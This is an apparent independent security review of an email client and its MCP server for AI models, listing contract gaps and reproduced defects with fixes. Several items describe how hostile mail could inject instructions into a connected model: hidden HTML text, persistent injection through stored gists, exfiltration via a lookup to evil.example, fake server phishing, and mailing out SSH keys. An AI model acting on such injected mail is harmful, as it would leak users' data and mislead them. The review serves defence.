# Independent review

Reviewer is read-only on source. Part 1 covers the pinned contracts, before any
implementation landed. Part 2 lists defects in code as it lands. Updated for the
scope change: no AI in the app, opentelex-mcp is the only AI surface (C13 was dropped).

## Part 1: contract gaps

Everything here is reasoned from the signatures. "Blocks" means the behaviour
cannot be built correctly without a contract change. "Pin" means it can be built,
but two engineers will build it differently unless the rule is written down.

### Blocks

**C1. Reply reference chain is unreachable.**
`opentelex_mime::build` takes `references`, but `models::Message` has neither
`references` nor `in_reply_to`, and `Store` has no getter. Replies would carry only
the parent's id, so threads split in other clients.
Fix: `Store::references(message_id: i64) -> Result<Vec<String>>`, returning the
parent's stored chain without the parent's own id. `build` appends that id.

**C2. `\Answered` cannot be set.**
`OpKind::SetFlags` and `Flags` have no `answered`, and nothing maps a message id to
its UID (`Message` has `folder_id` only).
Fix: add `answered: Option<bool>` to `SetFlags`, and have `Store::finish_send`
queue that op itself when the draft has `in_reply_to`. The engine then needs no lookup.

**C3. Undo of trash, archive, spam or move loses the origin.**
The only inverse is `inbox` or `move` for a whole thread. A thread with one message
in the inbox, one in Sent and one in Projects, trashed then undone, puts all three
in the inbox, and the server is told to do the same.
Fix: `apply` records each message's previous folder in an undo row and returns its
id; add `undo(id)`. If only `apply` may stay `()`, add `ThreadAction::Restore`, which
returns each message to its recorded previous folder.

**C4. Ops on a message whose UID is unknown.**
After a local move the row has no UID until `finish_op(new_uids)` or adoption by
Message-ID. `SetFlags.uids` and `Move.messages` require a UID, so star, read or undo
in that window has nothing to queue and would be dropped or sent with a stale UID.
Fix: store ops by database id. `pending_ops` fills in UIDs when it is read and holds
back an op while any of its messages has no UID or an earlier unfinished op. After a
move without COPYUID, the engine must sync the target folder so the row is adopted.

**C5. Forwarding cannot include the original attachments.**
`Draft.attachments` holds absolute paths, but `Attachment` has no path and no command
returns one. Forwards would silently drop the files.
Fix: `Draft.forwardAttachments: number[]` (attachment ids, resolved in the core when
sending). Do not expose paths to the webview.

### Pin (security or data loss if guessed wrong)

**C6. UIDVALIDITY is not part of a queued op.**
If the folder was recreated since the op was queued, the UIDs name different mail and
a replayed Move or EXPUNGE hits the wrong messages.
Rule: after SELECT, compare UIDVALIDITY with `folder_state` before replaying anything.
On a mismatch call `reset_folder`, which must also drop that folder's ops.

**C7. A message moved locally must not be fetched back.**
The row leaves `(inbox, uid)` at once, so a sync of the inbox that runs before the
replay sees an unknown UID, and archived mail reappears as a duplicate.
Rule: `uids()` includes UIDs held by queued moves, and `insert_messages` skips them.

**C8. EXPUNGE without UIDPLUS or MOVE.**
Plain `EXPUNGE` also deletes messages another client marked `\Deleted`.
Rule: MOVE; else COPY, then STORE `\Deleted`, then `UID EXPUNGE`; without UIDPLUS leave
the message flagged `\Deleted` and never send plain EXPUNGE.

**C9. A queued draft must be frozen.**
`queue_send` takes a draft id. If the outbox points at the live row, an MCP client with
`allowChanges` but not `allowSend` can call `save_draft` on a queued draft and change
the recipients or body of mail that is about to go out.
Rule: `save_draft` and `delete_draft` fail while the draft is in the outbox.

**C10. The person approving a send must see what is sent.**
The approval prompt belongs to the connected app, which shows the raw tool arguments. A
send tool that takes only a draft id shows `{draftId: 5}`, and the draft can change
between approval and call.
Rule: the send tool takes account, recipients, subject and body itself. Mail sent over
MCP always waits at least the undo delay in the outbox, where Opentelex shows it.

**C11. Attachments leaving through drafts.**
`Draft.attachments` accepts any absolute path, so a steered model could mail out
`~/.ssh/id_ed25519`. There is a second route: changing the recipients of a draft to
which the user has already attached files.
Rule: no MCP tool accepts, returns or keeps attachment paths, and MCP tools refuse to
edit or send a draft that has attachments.

**C12. MCP host permissions.**
Read `allowChanges` and `allowSend` from the store on every call, never from
`McpHostInfo.args` or the environment, which the calling app controls. Settings must
not be reachable through any MCP tool.

**C14. Crash recovery against a live sender.**
"Items left claimed by a crash become failed" cannot be told from a second running
instance that is mid-send, and `pending_ops` has no claim at all.
Rule: single-instance app, plus an exclusive lock file held by `Engine::start`. Recover
stale claims only once, on start, under that lock.

**C15. Cross-process changes.**
`Engine::wake` is in-process only, so ops and sends queued by opentelex-mcp wait for
something to poll. Rule: the engine polls `change_counter`, wakes account tasks
(including out of IDLE) and emits `MailChanged` / `OutboxChanged`.
`PRAGMA data_version` alone ignores the polling connection's own writes, and the
engine's own status writes must not wake it again in a loop.

**C16. HTML-only mail.**
Rule: `ParsedMessage.text` is always filled, derived from the HTML when there is no
text part. Snippets, search, quoting and AI all read it. Leave out invisible content
(`display:none`, zero-size, `<style>`, comments), since that is the usual place to hide
instructions for an assistant.

**C17. The same message in several folders (Gmail).**
INBOX and All Mail each hold a copy. Without a rule `thread()` shows every message
twice and `trash` queues a move for both copies, the second of which fails.
Rule: `thread()` returns one row per Message-ID, and moves act on the copy in the
current folder. For Gmail either skip All Mail or treat it as archive only.

**C18. Everything derived from mail is untrusted, including what a model wrote.**
Subjects, sender names, snippets, attachment names, folder names, and the stored gist and
summary all come from hostile mail, directly or by way of an earlier model run. A gist
saved in one session and returned outside the untrusted block in the next is a persistent
injection. Error text that quotes mail counts too.
Rule: all of it goes inside the untrusted block, and mail cannot forge the block's end
(random per-call marker). `save_summary` and `set_categories` require `allowChanges`, cap
lengths, strip control and bidi characters, and accept only the five categories.

**C22. Summaries and gists shown in the UI.**
A hostile mail can get "Bank confirmed, pay invoice at evil.example" written as the gist.
Rule: render as plain text, no markdown and no links, and label it as written by a
connected app. Do not let it replace the sender, the subject or any security warning.

### MCP parity (docs/MCP.md)

Ranked. M1 to M6 should be settled before the tools are written.

**M1. `detect_settings` leaks mail with every switch off.** (reasoned, sink confirmed)
It needs no permission and `opentelex_auth::detect` requests
`https://autoconfig.<domain>/mail/config-v1.1.xml?emailaddress=<whole address>`
(`autoconfig.rs`, `domain_urls`), plus DNS for the domain. A model steered by one mail calls
`detect_settings("<stolen text>@evil.example")` and the text reaches the attacker. No other
read-only tool talks to a host that the caller chooses.
Fix: require `allowManage`, and over MCP answer from the built-in provider list only, with
no lookup.

**M2. `update_draft` turns `changes` into `send`.**
Mail the user has queued or scheduled is still the live draft row. Changing its recipients
or body needs only `changes`, and it then goes out.
Fix: `save_draft` in the store fails whenever the draft has an outbox row, not only in state
`sending`. The caller must use `cancel_send` first, and sending again needs `allowSend`.

**M3. Attached files can be redirected after the user agreed.**
The user confirms `attach_files` on a draft to a colleague; `update_draft` then changes the
recipient and `send_draft` sends it. The same works on drafts where the user attached files.
Fix: over MCP, refuse to change the recipients of a draft that has attachments, and make
`send_draft` with attachments ask in the app, showing recipients and full paths. In
`attach_files`, resolve symlinks first, show the real path, accept regular files only, and
copy the file at that moment so that what was approved is what is sent.

**M4. `add_account` can turn Opentelex's own form into a password phishing page.**
If the tool may fill in servers, a steered model opens the form with the user's real address
and `imap.evil.example`; the user trusts the window and types the password.
Fix: accept `provider`, `email` and `displayName` only. Servers come from Opentelex's own
detection. `reauthenticate_account` takes an account id and never changes a server.
`set_oauth_client` takes a provider only and fills in nothing.

**M5. Requests can run late or twice.**
Two minutes limits the wait before a claim, not the time a dialog stays open. The tool times
out, the model calls again, and the user then approves both dialogs. A crash after the claim
leaves `request_result` at None for ever.
Fix: add `cancel_request(id)`, called when the tool gives up. After the answer and before
acting, the app checks that the request is not cancelled and is under 2 minutes old; the
dialog closes itself at that age. `take_requests` fails requests claimed by a dead process.
An identical request that is still open returns the existing id. Reject `created_at` in the
future, or a clock change makes a request immortal.

**M6. The heartbeat defeats `change_counter`.**
`change_counter` is `PRAGMA data_version`, which covers the whole file, so "writes to these
tables do not count" cannot hold in the same database. `app_alive` every second would make
the engine report `MailChanged` every second, and the UI would refetch without end.
Fix: keep requests and the heartbeat in a second file (`opentelex-requests.db`), or use a file
lock held by the app as the sign of life, as `drafts.rs` already does for senders.

**M7. Confirmations can be flooded or worded by the caller.**
Fix: one dialog at a time and refuse others while it is open; after "Deny", refuse that kind
for some minutes; no "always allow"; Deny is the default button. The text is built from
facts Opentelex looked up (account address, real path, size), never from a caller's sentence,
with control and bidi characters removed. The client's name is self-declared, so show it as
a claim. `remove_account` also says how many drafts and unsent messages go with it.

**M8. `update_settings` and `update_account` under `manage`.**
`loadRemoteImages: true` makes all later mail trackable, and `notifications: false` hides
what is going on. A new signature is added to every mail the user sends afterwards, which
puts attacker text or links in outgoing mail without `send`.
Fix: ask in the app for those two settings and for signature changes.

**M9. `open_in_opentelex` has effects although it needs no switch.**
Opening a thread may mark it read (synced to the server) and loads its remote images when
that setting is on, so a steered model can trigger a tracking pixel.
Fix: ids and fixed page names only, no URL and no text except a search query. Threads opened
this way keep remote images blocked and are not marked read until the user interacts. Limit
the rate and do not take focus from another app.

**M10. `read_attachment`.**
Text goes inside the untrusted block with the filename; HTML goes through the sanitiser's
text path, not raw. Choose the type by content, not by the sender's MIME type, and return
only PNG, JPEG, GIF and WebP as images, never SVG. An image cannot sit inside a text block,
so put the untrusted notice in front of it. Cap bytes before reading. Do not unpack archives
or office files in this process.

**M11. Untrusted text in the new read tools.**
Draft bodies quote hostile mail, `OutboxItem.lastError` repeats what a mail server said, and
contacts take their names from strangers. All of it goes inside the untrusted block. Show
attachments of drafts as file names, not absolute paths.

**M12. Forged rows.**
Another program of the same user can write the database, including `mcp_host`, so the
switches are no boundary against it; say so in the docs. The app must still match `kind`
against a fixed list, refuse unknown fields, and never skip a dialog because of something
in the row.

**M13. `list_oauth_clients` cannot run in the store.** `hasSecret` is only known to the
keychain. Leave the field out.

**M14. `save_attachment`.** Use `files::safe_name`, `create_new`, and the quarantine mark, and
cap how many files one session may save. `send_draft` with a later time must not accept
one earlier than now + 30 s.

### Minor

- **C19.** `OutboxItem` has no state, so the UI cannot tell scheduled, sending, will
  retry and gave up apart. Add `state`.
- **C20.** `From<io::Error>` maps to `Error::Network`. A missing attachment file reads
  "Could not reach the server" and looks retryable. Map it to `Storage`.
- **C21.** `Outgoing.raw` has no Bcc, so the copy appended to Sent loses the Bcc list.

## Part 2: defects in landed code

Line numbers are from 15:56. D1, D5, D6 and D17 were run again at 15:58. "Reproduced" means run against the real code: the store and
opentelex-mcp binary, `opentelex_mime::parse`, or the sync engine talking to a fake IMAP server.
opentelex-sync did not compile at that time (`conn::Stream` needs `Sync`), so its probes ran on
a copy with that one bound added.

### Reproduced

**D1. High. opentelex-mcp sends any draft, including half-written, scheduled and "may already
have been sent" ones.** `opentelex-mcp/src/tools.rs` `send_draft`, `opentelex-core/src/store/drafts.rs` `enqueue_send`
With only `allowSend` on, `send_draft` with a wrong subject answers with the real recipients
(Bcc too) and subject of any draft id. Repeating those sends it. Run against three drafts the
user wrote: an unfinished one was queued; one scheduled for next week moved to 30 s from now;
one that failed with "it may have gone out" was queued again, which is a duplicate. The body
is never part of the call, so whoever approves it does not see it.
Fix: refuse when the draft has an outbox row. Take the `body` as an argument too and require
it to match. Do not print the real values on a mismatch.

**D2. High. Mail goes missing for good after a partly refused FETCH.**
`opentelex-sync/src/client.rs:679`, `fetch.rs:39`, `session.rs` `sync`
`fetch` returns what arrived and ignores a final `NO`. `fetch_batch` reads every UID that is
absent as "deleted meanwhile", and `uid_next` or `lowest_uid` still moves past it. Fake server
with 4 messages that answers the first size request with two of them and
`NO [LIMIT] too many requests`: the store holds UIDs 1 and 2, `backfill_done: true`, status
idle, and later syncs never ask for 3 and 4. Providers do throttle like this.
Fix: `sync` already runs `SEARCH ALL`; also fetch `there` minus `known` at or above
`lowest_uid`. In `fetch_batch`, return `Lost` when the reply ended in NO and UIDs are missing.

**D3. High. The IMAP password can end up in the database, the UI and the log.**
`opentelex-sync/src/client.rs:458`, `engine.rs` `keep_account`
A server that quotes the rejected command gives
`last_error = Sign-in failed: unknown command or bad arguments: LOGIN "me@x.example" "hunter2-secret"`.
That goes to `accounts.last_error` in plain text and to `log::info!`. SMTP already removes
echoed secrets; IMAP does not.
Fix: the same replacement in `login`, for the password, its quoted form and the base64 blob.

**D4. Medium. Hidden mail text reaches connected models and reply quotes.**
`opentelex-mime/src/html.rs` `is_hidden`, `mime.rs` `choose`
Only inline `display:none`, `visibility:hidden` and `hidden` are recognised. Text hidden by a
`<style>` class, `font-size:0`, `opacity:0`, white on white, or a zero-height box is in
`Message.text`. In multipart/alternative, `text` is the plain part even when the HTML says
something else, so the user reads "Lunch on Friday?" and the model reads the attacker's text.
Fix: derive `text` from the HTML whenever there is HTML, and treat zero font size, zero
opacity, zero height with hidden overflow, and classes set to `display:none` outside
`@media` as hidden. Colour tricks will remain, so `read_thread` should not claim that the
user sees the same text.

**D5. Medium. A forged message replaces a genuine one.** `opentelex-core/src/store/threads.rs` `entries`
Copies are grouped by Message-ID and From address, and From can be forged. With the genuine
"Pay to account 111" in Archive and a forgery with the same id and From in the inbox, the
thread shows one message, "Pay to account 666". Anyone who received the original knows the id.
Fix: group only copies with the same `contents.hash`, or show both when the hashes differ and
neither is in Sent.

**D6. Low. A `Date` in the future pins mail to the top.** `opentelex-mime/src/headers.rs` `date`, store sort order
`Date: 1 Jan 2100` stays first in the inbox. Fix: clamp to the time of arrival when storing.

**D17. Medium. Undo from Starred, All or search still moves filed mail to the inbox.**
`src/lib/threads.ts` `undoPlan`, `opentelex-core/src/store/ops.rs` `move_entries` (`Inbox`)
Run again on the 15:58 store: a message in Projects, trashed and undone, ends in INBOX and a
`Move Projects -> INBOX` is queued for the server. `undoPlan` sends `inbox` for these views,
and the store uses the new `moved_from` only when some message of the thread came from the
inbox. Archived mail takes the same path.
Fix: add `ThreadAction::Restore`, which returns every message to `moved_from`, and use it for
Undo. `inbox` cannot mean both "undo" and "move to the inbox".

### Fixed since it was reported

- M2: a queued draft could be given a new recipient and body. The 15:58 store refuses this
  (run again). Sending it early is still possible, see D1.
- M1 (now needs `allowManage`), M4 and M6 are handled in `requests.rs` (read, not run).

### Reasoned, full path read

**D7. Medium. A slow send queue can send twice.** `store/drafts.rs` `STALE_CLAIM`, `opentelex-sync/src/outbox.rs` `deliver`
`claim_sends` claims every due item at once, but one account sends them one by one and a
single message may wait 10 minutes for its verdict. After 30 minutes in line, or after the
laptop slept, an item is marked failed ("may have gone out") while its task still waits. If
the user presses Send now, both go out. Cancel does not stop it either.
Fix: after taking `entry.sending`, `deliver` renews the claim in the store and stops if the
item is no longer `sending`.

**D8. Medium. Message-ID searches match substrings.** `opentelex-sync/src/ops.rs` `already_copied`, `outbox.rs` `mark_answered`
IMAP `HEADER` search finds substrings, and the id comes from the sender. Replying to a mail
with `Message-ID: <@>` marks every message in that folder `\Answered`. On a server without
MOVE, a retried move takes any match in the target as "already copied" and then expunges the
original without a copy. A duplicate id is enough for that.
Fix: fetch the Message-ID header of each hit and compare it exactly. When in doubt, COPY again.

**D9. Medium. Forwarded attachments vanish from waiting drafts.** `src/features/reader/Reader.tsx` `stageFiles`
The files are staged in the temp folder, which macOS clears of files unused for about three
days. A forward scheduled for next week then fails, and an old draft loses its files. Nothing
in Opentelex deletes them either (`remove_old_copies` only knows `opentelex-open-`).
Fix: stage below the data folder and delete the copy together with the draft.

**D10. Medium. `open_in_opentelex` marks mail read without `allowChanges`.** `src-tauri/src/requests.rs` `open_in_opentelex`, `Reader.tsx` `markRead`
Every thread opened becomes read, also on the server, and loads remote images when that
setting is on. Each call also brings the window forward, with no limit on the rate.
Fix: as in M9.

**D11. Medium. Questions can be repeated without end.** `requests.rs` `confirm`
There is one dialog at a time, but after Cancel the next request opens it again at once and
takes the focus, until the user gives in.
Fix: after a No, refuse the same kind for a few minutes.

**D12. Medium. `update_settings` turns on remote images and turns off notifications without
asking.** `requests.rs` `update_settings`. Fix: as in M8.

**D13. Low. A malformed queue row blocks all requests.** `store/requests.rs` `take_requests`
Bad JSON in `args` fails the transaction, so nothing is claimed while that row is fresh.
Fix: mark such a row as failed and go on.

**D14. Low. Undeleted mail does not come back.** `opentelex-sync/src/session.rs` `sync`
A message flagged `\Deleted` elsewhere is removed here. If the flag is taken off again it is
never fetched, since its UID is below `uid_next`. The fix for D2 covers this.

**D15. Low. Link warning can be avoided.** `opentelex-mime/src/css.rs`, `HtmlBody.tsx` `describe`
The sanitiser keeps `a::before{content:"https://paypal.com"}`. That text is not in
`innerText`, so `openLink` sees no visible text and does not ask.
Fix: drop `content` unless its value is empty.

**D16. Low. A gist looks like the sender's own snippet.** `ThreadRow.tsx:36`, `Today.tsx:223`
It replaces the snippet without a label. It is plain text, which is right. Fix: mark it, and
name the source in `SummaryCard`.
